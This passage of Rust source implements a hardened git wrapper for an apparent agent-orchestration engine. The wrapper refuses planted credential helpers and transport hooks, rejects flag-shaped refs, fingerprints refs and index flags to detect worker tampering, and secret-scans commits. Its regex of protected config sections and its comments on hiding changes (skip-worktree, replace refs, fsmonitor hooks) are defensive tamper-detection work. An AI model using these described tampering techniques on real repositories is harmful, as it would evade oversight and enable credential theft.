                // Exit 1 is "no matches": the repository scope is clean.
                return Ok(());
            }
            return Err(EngineError::Git(format!(
                "refusing a network git operation: cannot read this repository's \
                 own config to rule out a planted credential helper ({})",
                out.status
            )));
        }
        let stdout = String::from_utf8_lossy(&out.stdout);
        let mut offenders = std::collections::BTreeSet::new();
        for entry in stdout.split('\0') {
            if entry.is_empty() {
                continue;
            }
            // Git keys can themselves contain a URL, e.g.
            // credential.<url>.username. Preserve the actionable setting.
            let key = entry.split('\n').next().unwrap_or("");
            let display = match key.split_once('.').and_then(|(section, rest)| {
                rest.rsplit_once('.')
                    .map(|(scope, name)| (section, scope, name))
            }) {
                Some((section @ ("credential" | "url" | "http"), _, name)) => {
                    format!("{section}.[redacted].{name}")
                }
                Some(("remote", remote, name)) => {
                    format!("remote.{}.{name}", diagnostic_remote(remote))
                }
                _ => key.to_string(),
            };
            offenders.insert(display);
        }
        if offenders.is_empty() {
            return Ok(());
        }
        Err(EngineError::Git(format!(
            "refusing a network git operation: this repository's own config sets \
             {} — a credential helper, ssh command, URL rewrite or transport hook \
             in the scope a worker can write is an attack signal, not a setting. \
             Remove the key from .git/config (or .git/config.worktree) and re-run; \
             the operator's own ~/.gitconfig is untouched and still in force.",
            offenders.into_iter().collect::<Vec<_>>().join(", ")
        )))
    }

    /// Sha of `HEAD` (`git rev-parse HEAD`).
    pub fn head_sha(&self) -> Result<String> {
        Ok(self.run(&["rev-parse", "HEAD"])?.trim().to_string())
    }

    /// The shared git directory (`.git` in a plain checkout, the MAIN repo's
    /// git dir for a linked worktree) — where config, hooks, and refs live.
    /// Relative `--git-common-dir` output resolves against the repo root.
    pub fn git_common_dir(&self) -> Result<std::path::PathBuf> {
        let out = self.run(&["rev-parse", "--git-common-dir"])?;
        let path = std::path::PathBuf::from(out.trim());
        Ok(if path.is_absolute() {
            path
        } else {
            self.root.join(path)
        })
    }

    /// Actual repository config inputs after include refusal. Used before an
    /// enforced child starts; this read alone is not a concurrent-write guard.
    pub(crate) fn config_protection_paths(&self) -> Result<(PathBuf, PathBuf, bool)> {
        let common = self.git_common_dir()?;
        let git_dir = PathBuf::from(self.run(&["rev-parse", "--git-dir"])?.trim());
        let git_dir = if git_dir.is_absolute() {
            git_dir
        } else {
            self.root.join(git_dir)
        };
        // The common config enables this scope. A key in config.worktree
        // cannot hide that fact by overriding the effective query result.
        let out = self.probe_os(&[
            OsString::from("config"),
            OsString::from("--file"),
            git_path_arg(&std::path::absolute(common.join("config"))?).into_os_string(),
            OsString::from("--no-includes"),
            OsString::from("--bool"),
            OsString::from("--get"),
            OsString::from("extensions.worktreeConfig"),
        ])?;
        let enabled = if out.status.success() {
            match std::str::from_utf8(&out.stdout).map(str::trim) {
                Ok("true") => true,
                Ok("false") => false,
                _ => {
                    return Err(EngineError::Git(
                        "invalid worktree configuration scope".into(),
                    ))
                }
            }
        } else if out.status.code() == Some(1) {
            false
        } else {
            return Err(EngineError::Git(
                "cannot determine worktree configuration scope".into(),
            ));
        };
        Ok((git_dir, common, enabled))
    }

    /// Mission-significant refs for the tamper fingerprint: the CONTENT of
    /// `refs/heads/kranz/*` (mission branches — a validator force-moving one
    /// retargets the deliverable), `refs/tags/*`, AND `refs/replace/*` (a
    /// replace ref changes how EVERY later git command resolves an object —
    /// `git show <base>` renders a fake without HEAD, status, heads, or tags
    /// moving), plus the COUNT of all `refs/heads/*` (a validator-created
    /// sneaky branch shows as count+1).
    ///
    /// `refs/remotes/*` is excluded (ambient mirror state: any operator/CI
    /// fetch), and other local heads' CONTENT is excluded too — the operator
    /// committing to `main` mid-round is ambient work, not tamper (mission
    /// m-83d1ed's second tripwire fire was exactly that: the instrumented
    /// `refs` field catching the operator's own push to main).
    pub fn for_each_ref(&self) -> Result<String> {
        let scoped = self.run(&[
            "for-each-ref",
            "--format=%(refname) %(objectname)",
            "refs/heads/kranz",
            "refs/tags",
            "refs/replace",
        ])?;
        let all_heads = self.run(&["for-each-ref", "--format=%(refname)", "refs/heads"])?;
        let count = all_heads.lines().filter(|l| !l.trim().is_empty()).count();
        Ok(format!("{scoped}heads-count: {count}\n"))
    }

    /// Delivery is pinned to a commit, not to the set of every branch and
    /// tag on the host. Still watch HEAD's attachment, this mission's refs
    /// and *all* replacement objects, even if the checked-out files match.
    pub(crate) fn final_gate_refs(&self, mission: &crate::types::Mission) -> Result<String> {
        let attachment = self.run(&["rev-parse", "--symbolic-full-name", "HEAD"])?;
        let refs = self.run(&[
            "for-each-ref",
            "--format=%(refname) %(objectname) %(symref)",
            &format!("refs/heads/{}", mission.mission_branch),
            &format!("refs/heads/kranz/wt/{}", mission.id),
            &format!("refs/heads/kranz/pool/{}", mission.id),
            &format!("refs/tags/kranz/{}", mission.id),
            "refs/replace",
        ])?;
        Ok(format!("{attachment}{refs}"))
    }

    /// Ask Git to parse both local scopes. Include execution, transport,
    /// checkout, index and object interpretation settings, regardless of the
    /// hardened handle's own overrides. Unrelated branch tracking, UI state,
    /// identity and comments can change while a gate is running.
    pub(crate) fn final_gate_config(&self) -> Result<String> {
        const PROTECTED: &str = "^(alias|core|extensions|include|includeif|filter|merge|diff|\
            interactive|commit|gpg|credential|protocol|http|url|remote|\
            push|fetch|submodule|uploadpack|receive|transfer|fsck|safe|index|checkout|\
            sparse|worktree|maintenance|gc|pager|difftool|mergetool|rebase|sequence|\
            tar|mailmap|trace2|bundle|feature)\\.|^user\\.signingkey$";
        let out = self.spawn_git(
            &[
                "config",
                "--no-includes",
                "--null",
                "--get-regexp",
                PROTECTED,
            ]
            .map(OsString::from),
            UserConfig::Ignored,
            ExecFlags::None,
        )?;
        match out.status.code() {
            Some(0) => String::from_utf8(out.stdout)
                .map_err(|_| EngineError::Git("cannot verify non-UTF-8 Git settings".into())),
            Some(1) => Ok(String::new()),
            _ => Err(EngineError::Git("cannot verify local Git settings".into())),
        }
    }

    /// Name of the currently checked-out branch (`"HEAD"` when detached).
    pub fn current_branch(&self) -> Result<String> {
        Ok(self
            .run(&["rev-parse", "--abbrev-ref", "HEAD"])?
            .trim()
            .to_string())
    }

    /// Commit a LOCAL BRANCH points at, resolved as `refs/heads/<name>` and
    /// never by short name. `git rev-parse main` prefers `refs/tags/main`
    /// over the branch, and refs are worker-writable, so a short-name lookup
    /// lets a tag stand in for the base or mission branch (2026-11-10 audit
    /// H3). Use this wherever a branch is meant; [`Self::rev_parse`] is for
    /// SHAs and expressions.
    ///
    /// `current_branch` reports `heads/<name>` when a same-named tag exists
    /// and `HEAD` when detached, so both recorded spellings are accepted.
    pub fn branch_tip(&self, name: &str) -> Result<String> {
        if name.starts_with('-') {
            return Err(EngineError::Git(format!(
                "refusing branch lookup of flag-shaped name {name:?}"
            )));
        }
        let spec = match name {
            "HEAD" => "HEAD^{commit}".to_string(),
            _ => format!(
                "refs/heads/{}^{{commit}}",
                name.strip_prefix("heads/").unwrap_or(name)
            ),
        };
        Ok(self
            .run(&["rev-parse", "--verify", "--end-of-options", &spec])?
            .trim()
            .to_string())
    }

    /// Offline reads for the evidence exporter. Branches come from the log,
    /// so use literal full refs and never interpret them as revisions.
    fn evidence_read(&self, args: &[&str]) -> Option<String> {
        self.exec_disable_flags.as_ref()?;
        let args: Vec<_> = args.iter().map(OsString::from).collect();
        let output = self
            .spawn_git(&args, UserConfig::Ignored, ExecFlags::Evidence)
            .ok()?;
        output
            .status
            .success()
            .then(|| String::from_utf8(output.stdout).ok())?
    }

    pub(crate) fn evidence_branch(&self, branch: &str) -> Option<String> {
        // `current_branch` records `heads/<name>` beside a same-named tag.
        let name = format!(
            "refs/heads/{}",
            branch.strip_prefix("heads/").unwrap_or(branch)
        );
        self.evidence_read(&["check-ref-format", &name])?;
        self.evidence_read(&["show-ref", "--verify", "--hash", "--", &name])
            .map(|s| s.trim().to_owned())
    }

    /// Refuse a tag in place of a commit, a missing tree, or a branch
    /// unrelated to its pinned base. Only full object IDs enter revisions.
    pub(crate) fn evidence_tree(&self, head: &str, base: Option<&str>) -> Option<String> {
        let oid = |s: &str| matches!(s.len(), 40 | 64) && s.bytes().all(|b| b.is_ascii_hexdigit());
        if !oid(head) || self.evidence_read(&["cat-file", "-t", head])?.trim() != "commit" {
            return None;
        }
        if let Some(base) = base {
            if !oid(base) || base.len() != head.len() || base.eq_ignore_ascii_case(head) {
                return None;
            }
            self.evidence_read(&["merge-base", "--is-ancestor", base, head])?;
        }
        let tree = self.evidence_read(&[
            "rev-parse",
            "--verify",
            "--end-of-options",
            &format!("{head}^{{tree}}"),
        ])?;
        let tree = tree.trim();
        (oid(tree) && tree.len() == head.len()).then(|| tree.to_owned())
    }

    /// An observed, unambiguous two-parent merge into the recorded base.
    /// A squash, fast-forward, or coincidentally containing branch is not
    /// evidence of a specific integration commit.
    pub(crate) fn evidence_merge(&self, head: &str, branch: &str) -> Option<String> {
        let base = self.evidence_branch(branch)?;
        if ![head, &base]
            .iter()
            .all(|s| matches!(s.len(), 40 | 64) && s.bytes().all(|b| b.is_ascii_hexdigit()))
        {
            return None;
        }
        let rows = self.evidence_read(&[
            "rev-list",
            "--first-parent",
            "--merges",
            "--parents",
            &format!("{head}..{base}"),
            "--",
        ])?;
        let mut matches = rows.lines().filter_map(|row| {
            let mut fields = row.split_whitespace();
            let sha = fields.next()?;
            fields.next()?;
            (fields.next()? == head && fields.next().is_none()).then_some(sha)
        });
        let sha = matches.next()?;
        matches.next().is_none().then(|| sha.to_owned())
    }

    /// Reject intervening commits and second parents during report sealing.
    pub(crate) fn has_only_parent(&self, tip: &str, parent: &str) -> Result<bool> {
        let row = self.run(&["rev-list", "--parents", "-1", tip, "--"])?;
        Ok(row.split_whitespace().eq([tip, parent]))
    }

    /// Sha of an arbitrary ref (`git rev-parse <refname>`).
    ///
    /// Rejects a flag-shaped `refname` (leading `-`) with an
    /// [`EngineError::Git`] before invoking git, mirroring the guard on
    /// [`GitRepo::add_worktree`]/[`GitRepo::merge_no_ff`]/
    /// [`GitRepo::push_mission_branch`].
    pub fn rev_parse(&self, refname: &str) -> Result<String> {
        if refname.starts_with('-') {
            return Err(EngineError::Git(format!(
                "refusing rev-parse of flag-shaped ref {refname:?}"
            )));
        }
        Ok(self.run(&["rev-parse", refname])?.trim().to_string())
    }

    /// Whether `ancestor` is an ancestor of (or equal to) `descendant`
    /// (`git merge-base --is-ancestor <ancestor> <descendant>`).
    ///
    /// git's contract: exit 0 => `Ok(true)`; exit 1 => `Ok(false)`; any other
    /// exit code is a real git failure, surfaced as [`EngineError::Git`].
    /// Rejects a flag-shaped `ancestor`/`descendant` (leading `-`) before
    /// invoking git, mirroring [`GitRepo::rev_parse`]/[`GitRepo::merge_no_ff`].
    pub fn is_ancestor(&self, ancestor: &str, descendant: &str) -> Result<bool> {
        for slot in [ancestor, descendant] {
            if slot.starts_with('-') {
                return Err(EngineError::Git(format!(
                    "refusing is_ancestor with flag-shaped ref {slot:?}"
                )));
            }
        }
        let out = self.probe(&["merge-base", "--is-ancestor", ancestor, descendant])?;
        match out.status.code() {
            Some(0) => Ok(true),
            Some(1) => Ok(false),
            _ => Err(EngineError::Git(format!(
                "git merge-base --is-ancestor {ancestor} {descendant} failed ({}): {}",
                out.status,
                failure_detail(&out)
            ))),
        }
    }

    /// Whether a local branch of this name exists.
    pub fn branch_exists(&self, name: &str) -> Result<bool> {
        let git_ref = format!("refs/heads/{name}");
        let out = self.probe(&["rev-parse", "--verify", "--quiet", &git_ref])?;
        Ok(out.status.success())
    }

    /// Create branch `name` at `from` (a sha or ref), or at `HEAD` when
    /// `from` is `None`. Does not check the branch out.
    pub fn create_branch(&self, name: &str, from: Option<&str>) -> Result<()> {
        if name.starts_with('-') {
            return Err(EngineError::Git(format!(
                "refusing create_branch with flag-shaped name {name:?}"
            )));
        }
        let mut args = vec!["branch", name];
        if let Some(start) = from {
            if start.starts_with('-') {
                return Err(EngineError::Git(format!(
                    "refusing create_branch with flag-shaped start ref {start:?}"
                )));
            }
            args.push(start);
        }
        self.run(&args)?;
        Ok(())
    }

    /// Check out an existing branch (or any committish).
    pub fn checkout(&self, name: &str) -> Result<()> {
        if name.starts_with('-') {
            return Err(EngineError::Git(format!(
                "refusing checkout with flag-shaped ref {name:?}"
            )));
        }
        self.run(&["checkout", name])?;
        Ok(())
    }

    /// True when the working tree has no changes at all. `--porcelain`
    /// output includes untracked files, so those count as dirty too.
    pub fn is_clean(&self) -> Result<bool> {
        Ok(self.run(&["status", "--porcelain"])?.trim().is_empty())
    }

    /// Full `git status --porcelain` (v1) output: index + worktree status of
    /// tracked files plus untracked non-ignored paths, respecting .gitignore
    /// (so build-artifact churn like `target/` and the gitignored `.kranz`
    /// runtime never appears). The validator immutability fingerprint
    /// ([`crate::validator_integrity`]) compares this verbatim across a
    /// session; v1's C-quoting keeps even exotic paths to one line per entry.
    pub fn porcelain_status(&self) -> Result<String> {
        // --untracked-files=all: the default collapses untracked DIRECTORIES
        // (`?? dir/`), so files added inside an already-untracked dir would
        // be invisible to the validator-integrity fingerprint (review 2 pass).
        self.run(&["status", "--porcelain", "--untracked-files=all"])
    }

    /// `git ls-files -v`: every index entry with its flag column (`S` =
    /// skip-worktree, lowercase = assume-unchanged). A `skip-worktree` flag
    /// hides worktree modifications from `git status` entirely (4th-pass
    /// review: set the flag, overwrite the file, HEAD and porcelain both
    /// unchanged), so the immutability fingerprint covers the flags too.
    pub fn ls_files_v(&self) -> Result<String> {
        self.run(&["ls-files", "-v"])
    }

    /// Like [`Self::is_clean`] but ignoring untracked files: `true` when no
    /// TRACKED file is modified, staged, or deleted. Untracked files never
    /// block a branch switch (git carries them across), so restore-checkout
    /// paths use this rather than full cleanliness.
    pub fn is_clean_tracked(&self) -> Result<bool> {
        Ok(self
            .run(&["status", "--porcelain", "--untracked-files=no"])?
            .trim()
            .is_empty())
    }

    /// Like [`Self::is_clean_tracked`], but also rejects index flags that can
    /// hide working-tree changes (`assume-unchanged`, `skip-worktree`, or
    /// fsmonitor-valid).
    ///
    /// Scratch merge worktrees are never sparse and never need either flag,
    /// so every tracked entry must have git's normal `H` tag.
    pub fn is_clean_tracked_strict(&self) -> Result<bool> {
        if !self.is_clean_tracked()? {
            return Ok(false);
        }
        self.has_normal_index_entries()
    }

    /// Read index flags without invoking repository hooks or refreshing away
    /// evidence of hidden working-tree changes.
    pub(crate) fn has_normal_index_entries(&self) -> Result<bool> {
        Ok(self
            .run_seeing_fsmonitor(&["ls-files", "-v", "-f"])?
            .lines()
            .all(|line| line.starts_with("H ")))
    }

    /// Whether one tracked path has Git's normal index tag. Lowercase tags
    /// (`assume-unchanged` or fsmonitor-valid) and `S` (`skip-worktree`) can
    /// hide worktree bytes from ordinary diff/status commands and must not
    /// guard a trust decision.
    pub fn has_normal_index_entry(&self, path: &str) -> Result<bool> {
        let output = self.run_seeing_fsmonitor(&["ls-files", "-v", "-f", "--", path])?;
        let mut lines = output.lines();
        Ok(lines.next() == Some(format!("H {path}").as_str()) && lines.next().is_none())
    }

    /// `git ls-files` for the two index-flag DETECTIONS above, run with the
    /// repository's own `core.fsmonitor` setting left visible.
    ///
    /// The hardened handle neutralizes `core.fsmonitor=` because `git status`
    /// would otherwise execute a planted hook. But git only reports the
    /// fsmonitor-valid tag (`h`) when fsmonitor is CONFIGURED: with the key
    /// blanked, `ls-files -f` prints the ordinary `H` and the detection reads
    /// a flag-hidden file as clean — which is precisely the trust decision
    /// these two callers exist to refuse. `ls-files` reads the index without
    /// refreshing it and never invokes the hook (probed 2026-09-02: a
    /// `core.fsmonitor` script pointed at a sentinel is not run by
    /// `ls-files -f`), so keeping this one key visible costs nothing. Every
    /// other neutralization, and the nulled user/system config, stay in
    /// place.
    fn run_seeing_fsmonitor(&self, args: &[&str]) -> Result<String> {
        let os: Vec<OsString> = args.iter().map(OsString::from).collect();
        let out = self.spawn_git(&os, UserConfig::Ignored, ExecFlags::SeeingFsmonitor)?;
        check_status(&os, out)
    }

    /// `git add -A` then `git commit -m <message>`; returns the new head sha.
    ///
    /// A no-change commit attempt exits non-zero, so it surfaces as an
    /// [`EngineError::Git`] carrying git's own "nothing to commit" output.
    pub fn add_all_and_commit(&self, message: &str) -> Result<String> {
        self.run(&["add", "-A"])?;
        self.run(&["commit", "-m", message])?;
        self.head_sha()
    }

    /// Paths currently dirty in the working tree (`git status --porcelain`),
    /// relative to the repo root. Empty when clean.
    pub fn dirty_paths(&self) -> Result<Vec<PathBuf>> {
        let out = self.run(&["status", "--porcelain", "-z"])?;
        let mut paths = Vec::new();
        // Porcelain -z records: XY<space>path\0, or for rename/copy
        // XY<space>newpath\0oldpath\0. Walk byte-wise so a bare oldpath
        // record is not mistaken for a status line.
        let bytes = out.as_bytes();
        let mut i = 0;
        while i < bytes.len() {
            if bytes[i] == 0 {
                i += 1;
                continue;
            }
            let start = i;
            while i < bytes.len() && bytes[i] != 0 {
                i += 1;
            }
            let entry = std::str::from_utf8(&bytes[start..i]).unwrap_or("");
            i += 1; // skip NUL
            if entry.len() < 4 {
                continue;
            }
            let status = &entry[..2];
            let path = if entry.as_bytes().get(2) == Some(&b' ') {
                &entry[3..]
            } else {
                entry.trim()
            };
            if path.is_empty() {
                continue;
            }
            paths.push(PathBuf::from(path));
            // Rename/copy: the record continues as `\0oldpath\0`. The source
            // path is part of the same change — a staged `git mv a b` must
            // report BOTH `b` and `a`, or a checkpoint commit scoped to the
            // dirty set commits only `b` and leaves the staged `D a` behind —
            // so it joins the dirty set rather than being skipped.
            if status.contains('R') || status.contains('C') {
                let old_start = i;
                while i < bytes.len() && bytes[i] != 0 {
                    i += 1;
                }
                let old = std::str::from_utf8(&bytes[old_start..i]).unwrap_or("");
                if i < bytes.len() {
                    i += 1; // skip NUL after oldpath
                }
                if !old.is_empty() {
                    paths.push(PathBuf::from(old));
                }
            }
        }
        Ok(paths)
    }

    /// Stage and commit only currently-dirty paths (scoped checkpoint).
    /// Prefer this over [`Self::add_all_and_commit`] for engine checkpoints so
    /// a concurrent operator edit outside the worker's tree is not scooped in
    /// via `git add -A`. No-op (returns current HEAD) when the tree is clean.
    ///
    /// A secret-scan refusal is reported as
    /// [`CheckpointOutcome::RefusedBySecretScan`], never as an `Err` —
    /// checkpoint callers sit on the mission loop and must record the refusal
    /// instead of erroring the run (see [`CheckpointOutcome`]). Real git
    /// failures still propagate.
    pub fn commit_dirty_paths(&self, message: &str) -> Result<CheckpointOutcome> {
        let paths = self.dirty_paths()?;
        if paths.is_empty() {
            return Ok(CheckpointOutcome::Committed(self.head_sha()?));
        }
        let refs: Vec<&Path> = paths.iter().map(PathBuf::as_path).collect();
        if let Some(detail) = self.secret_scan_refusal(&refs) {
            return Ok(CheckpointOutcome::RefusedBySecretScan { detail });
        }
        Ok(CheckpointOutcome::Committed(
            self.commit_paths_unscanned(&refs, message)?,
        ))
    }

    /// Stage and commit only the given paths; returns the new head sha.
    ///
    /// Paths may be absolute or relative to the repo root. Content staged
    /// for *other* paths is left staged and untouched (`git commit -- <paths>`
    /// commits just the named pathspecs).
    ///
    /// Idempotent: if staging the named paths yields no change (e.g. a
    /// crash-replayed re-commit of byte-identical files), this is a no-op that
    /// returns the current head rather than an empty-commit error. An empty
    /// `paths` slice is still rejected up front.
    pub fn commit_paths(&self, paths: &[&Path], message: &str) -> Result<String> {
        if paths.is_empty() {
            return Err(EngineError::Git("commit_paths: no paths given".into()));
        }
        // Durable-record commits (plans, reports) treat a scan refusal as a
        // hard error: the engine authored those files itself, so a finding
        // there is a bug, not a worker leftover to route around. Checkpoint
        // callers go through commit_dirty_paths, which surfaces the same
        // refusal as a CheckpointOutcome instead.
        if let Some(detail) = self.secret_scan_refusal(paths) {
            return Err(EngineError::Git(detail));
        }
        self.commit_paths_unscanned(paths, message)
    }

    /// The formatted refusal message when the engine secret scan (minus
    /// allowlisted fingerprints) finds anything in `paths`, or `None` when
    /// the commit may proceed. The message names the findings via
    /// [`scrub::format_findings`] (rule ids + fingerprints, never raw secret
    /// bytes) and the allowlist path for a reviewed waiver.
    fn secret_scan_refusal(&self, paths: &[&Path]) -> Option<String> {
        let allowed = std::fs::read_to_string(self.root.join(scrub::SECRET_ALLOWLIST_PATH))
            .ok()
            .map(|text| scrub::read_allowlist_text(&text))
            .unwrap_or_default();
        // Split the dirty paths: TRACKED files scan only the mission's added
        // lines (git diff HEAD) — a mission must not be refused for
        // pre-existing base content in a file it merely touches (m-0f1abd,
        // checkpoint-refused twice by unchanged base code). NEW (untracked)
        // files still scan full-file — `git diff HEAD` never sees them and
        // their whole content is added lines anyway.
        let (mut tracked, mut new_files) = (Vec::new(), Vec::new());
        for path in paths {
            let in_index = self
                .run_os(&[
                    "ls-files".into(),
                    "--error-unmatch".into(),
                    "--".into(),
                    path.as_os_str().to_os_string(),
                ])
                .is_ok();
            if in_index {
                tracked.push(*path);
            } else {
                new_files.push(*path);
            }
        }

        let mut findings = Vec::new();
        if !tracked.is_empty() {
            // A diff that cannot be read (git error, timeout, over the output
            // cap) is a refusal, not "no findings": the commit would
            // otherwise go through unscanned.
            let diff = match self.diff_head_paths(&tracked) {
                Ok(diff) => diff,
                Err(e) => {
                    return Some(format!(
                        "secret scan could not read the diff of the changed files, so the \
                         engine commit is refused rather than made unscanned: {e}"
                    ))
                }
            };
            findings.extend(scrub::scan_unified_diff(&diff));
        }
        if !new_files.is_empty() {
            findings.extend(scrub::scan_paths(&self.root, &new_files));
        }
        let findings = scrub::filter_allowed(findings, &allowed);
        if findings.is_empty() {
            None
        } else {
            Some(format!(
                "secret scan blocked engine commit; add a fingerprint to {} only for a reviewed false positive:\n{}",
                scrub::SECRET_ALLOWLIST_PATH,
                scrub::format_findings(&findings)
            ))
        }
    }

    /// Scan each commit reachable from the tip but not the base. A later
    /// deletion cannot remove bytes from history. A merge's first-parent
    /// patch covers resolution edits, and traversal visits its other parents.
    pub fn scan_commit_history(&self, from: &str, to: &str) -> Result<Vec<scrub::SecretFinding>> {
        if self.run(&["rev-parse", "--is-shallow-repository"])?.trim() != "false" {
            return Err(EngineError::Git(
                "secret scan requires complete history".into(),
            ));
        }
        let commit = |name: &str| -> Result<String> {
            let spec = format!("{name}^{{commit}}");
            Ok(self
                .run(&["rev-parse", "--verify", "--end-of-options", &spec])?
                .trim()
                .to_owned())
        };
        let tip = commit(to)?;
        // The first push workflow uses the empty tree as its lower bound.
        let range = if from == "4b825dc642cb6eb9a060e54bf8d69288fbee4904" {
            tip
        } else {
            format!("{}..{tip}", commit(from)?)
        };
        let commits = self.run(&["rev-list", &range, "--"])?;
        let mut findings = Vec::new();
        for sha in commits.lines() {
            let message = self.run(&["show", "-s", "--format=%B", sha, "--"])?;
            findings.extend(scrub::scan_text_at(&message, &format!("commit {sha}")));
            let patch = self.run(&[
                "show",
                "--format=",
                "--patch",
                "--root",
                "--diff-merges=first-parent",
                "--no-color",
                "--no-ext-diff",
                "--no-textconv",
                "--no-renames",
                "--text",
                sha,
                "--",
            ])?;
            findings.extend(scrub::scan_unified_diff(&patch));
        }
        Ok(findings)
    }

    /// Unwaived findings in the commit history of the range.
    ///
    /// The allowlist is read from `allowlist_sha` via [`Self::show_file`], a
    /// commit chosen SEPARATELY from `from`: a mission's own edits to its
    /// allowlist inside the scanned range must waive nothing, so callers that
    /// need that guarantee (e.g. [`Self::secret_scan_range_refusal`]) pin
    /// `allowlist_sha` to a commit outside the range — typically the base
    /// the range is measured from, before the mission could have touched it.
    /// `None` means an empty allowlist (waives nothing), as does a missing
    /// allowlist file at `allowlist_sha`. A git error reading the diff or the
    /// allowlist commit is always an `Err`, never an empty `Ok(vec![])`: a
    /// scan that cannot read its inputs must not report a silent pass.
    pub fn secret_scan_range(
        &self,
        allowlist_sha: Option<&str>,
        from: &str,
        to: &str,
    ) -> Result<Vec<scrub::SecretFinding>> {
        let findings = self.scan_commit_history(from, to)?;
        self.filter_pinned_findings(allowlist_sha, findings)
    }

    /// Check whether a worker can still remove flagged lines from the tip.
    /// This only guides retries. Completion always requires a clean history.
    pub(crate) fn secret_scan_feature_diff(
        &self,
        allowlist_sha: Option<&str>,
        from: &str,
        to: &str,
    ) -> Result<Vec<scrub::SecretFinding>> {
        let findings = scrub::scan_unified_diff(&self.diff_full(from, to)?);
        self.filter_pinned_findings(allowlist_sha, findings)
    }

    fn filter_pinned_findings(
        &self,
        allowlist_sha: Option<&str>,
        findings: Vec<scrub::SecretFinding>,
    ) -> Result<Vec<scrub::SecretFinding>> {
        let allowed = match allowlist_sha {
            Some(sha) => self
                .show_file(sha, scrub::SECRET_ALLOWLIST_PATH)?
                .map(|bytes| scrub::read_allowlist_text(&String::from_utf8_lossy(&bytes)))
                .unwrap_or_default(),
            None => Default::default(),
        };
        Ok(scrub::filter_allowed(findings, &allowed))
    }

    /// The refusal message when the added lines of `base_sha..tip` carry a
    /// secret finding, or `None` when the range is clean.
    ///
    /// This is the scan a ref must pass before it LEAVES the machine
    /// (`kranz exec --push`): worker-authored commits are not covered by the
    /// checkpoint scan, and the only other whole-range scan runs at local
    /// merge, which a pushed branch never reaches. The allowlist is read from
    /// `base_sha`, the commit pinned at plan approval, so a fingerprint the
    /// mission added to its own allowlist waives nothing. A diff that cannot
    /// be read is an error, never a pass.
    pub fn secret_scan_range_refusal(&self, base_sha: &str, tip: &str) -> Result<Option<String>> {
        let findings = self.secret_scan_range(Some(base_sha), base_sha, tip)?;
        Ok((!findings.is_empty()).then(|| {
            format!(
                "secret scan found {} finding(s) in {base_sha}..{tip}. This approval pins its allowlist. \
                 Rotate exposed credentials. Start a fresh mission from a clean base. Add a \
                 fingerprint to {} on the base before approval only for a reviewed false positive.\n{}",
                findings.len(),
                scrub::SECRET_ALLOWLIST_PATH,
                scrub::format_findings(&findings)
            )
        }))
    }

    /// [`Self::commit_paths`] minus the secret scan. Private on purpose:
    /// every public commit path must either run the scan (commit_paths) or
    /// surface its refusal as a [`CheckpointOutcome`] (commit_dirty_paths).
    fn commit_paths_unscanned(&self, paths: &[&Path], message: &str) -> Result<String> {
        let path_args = paths.iter().map(|p| p.as_os_str().to_os_string());

        // `git add` fatals ("pathspec ... did not match any files") on a path
        // that is gone from BOTH the working tree and the index — exactly a
        // rename/copy source whose deletion `git mv` already staged. Such a
        // path needs no staging (the commit pathspec below still carries the
        // staged deletion into the commit), so it is left out of the add. A
        // path merely deleted from the working tree but still in the index
        // stays in: `git add` stages that removal.
        let add_paths = self.addable_paths(paths)?;
        if !add_paths.is_empty() {
            let mut add: Vec<OsString> = vec!["add".into(), "--".into()];
            add.extend(add_paths.iter().map(|p| p.as_os_str().to_os_string()));
            self.run_os(&add)?;
        }

        // Idempotent: if staging these pathspecs produced nothing (e.g. a
        // crash-replayed re-approval that rewrites byte-identical files), skip
        // the commit and return the unchanged head. `git commit` errors on an
        // empty commit, which would otherwise wedge the caller on replay.
        let mut staged: Vec<OsString> = vec![
            "diff".into(),
            "--cached".into(),
            "--name-only".into(),
            "--".into(),
        ];
        staged.extend(path_args.clone());
        if self.run_os(&staged)?.trim().is_empty() {
            return self.head_sha();
        }

        let mut commit: Vec<OsString> =
            vec!["commit".into(), "-m".into(), message.into(), "--".into()];
        commit.extend(path_args);
        self.run_os(&commit)?;

        self.head_sha()
    }

    /// The subset of `paths` that `git add` can act on: present in the
    /// working tree (`symlink_metadata`, so a dangling symlink still counts)
    /// or still known to the index (a working-tree deletion whose removal
    /// `git add` stages). A path in NEITHER — e.g. the source of an
    /// already-staged rename — would make `git add` fail with "pathspec did
    /// not match any files", and has nothing left to stage anyway.
    fn addable_paths<'a>(&self, paths: &[&'a Path]) -> Result<Vec<&'a Path>> {
        let missing: Vec<&Path> = paths
            .iter()
            .copied()
            .filter(|p| {
                let full = if p.is_absolute() {
                    p.to_path_buf()
                } else {
                    self.root.join(p)
                };
                std::fs::symlink_metadata(full).is_err()
            })
            .collect();
        if missing.is_empty() {
            return Ok(paths.to_vec());
        }
        // One batched index probe for the disk-missing subset. `git ls-files`
        // exits 0 with empty output for pathspecs that match nothing, and
        // prints matches relative to the repo root.
        let mut ls: Vec<OsString> = vec!["ls-files".into(), "-z".into(), "--".into()];
        ls.extend(missing.iter().map(|p| p.as_os_str().to_os_string()));
        let in_index: std::collections::HashSet<PathBuf> = self
            .run_os(&ls)?
            .split('\0')
            .filter(|s| !s.is_empty())
            .map(PathBuf::from)
            .collect();
        Ok(paths
            .iter()
            .copied()
            .filter(|p| {
                let rel = p.strip_prefix(&self.root).unwrap_or(p);
                std::fs::symlink_metadata(self.root.join(rel)).is_ok() || in_index.contains(rel)
            })
            .collect())
    }

    /// Commits reachable from `to` but not `from` (`from..to`), oldest first.
    pub fn commits_between(&self, from: &str, to: &str) -> Result<Vec<CommitInfo>> {
        for slot in [from, to] {
            if slot.starts_with('-') {
                return Err(EngineError::Git(format!(
                    "refusing commits_between with flag-shaped ref {slot:?}"
                )));
            }
        }
        let range = format!("{from}..{to}");
        // %x09 = tab separator; a subject can contain anything but a newline.
        let out = self.run(&["log", "--reverse", "--format=%H%x09%s", &range])?;
        let mut commits = Vec::new();
        for line in out.lines() {
            // `lines()` strips \n; strip a stray \r for CRLF robustness (§9).
            let line = line.trim_end_matches('\r');
            if line.is_empty() {
                continue;
            }
            let (sha, subject) = line.split_once('\t').unwrap_or((line, ""));
            commits.push(CommitInfo {
                sha: sha.to_string(),
                subject: subject.to_string(),
            });
        }
        Ok(commits)
    }

    /// Count merge commits reachable from `to` but not `from`.
    pub fn merge_commit_count(&self, from: &str, to: &str) -> Result<usize> {
        for slot in [from, to] {
            if slot.starts_with('-') {
                return Err(EngineError::Git(format!(
                    "refusing merge_commit_count with flag-shaped ref {slot:?}"
                )));
            }
        }
        let range = format!("{from}..{to}");
        let out = self.run(&["rev-list", "--merges", "--count", &range])?;
        out.trim().parse::<usize>().map_err(|e| {
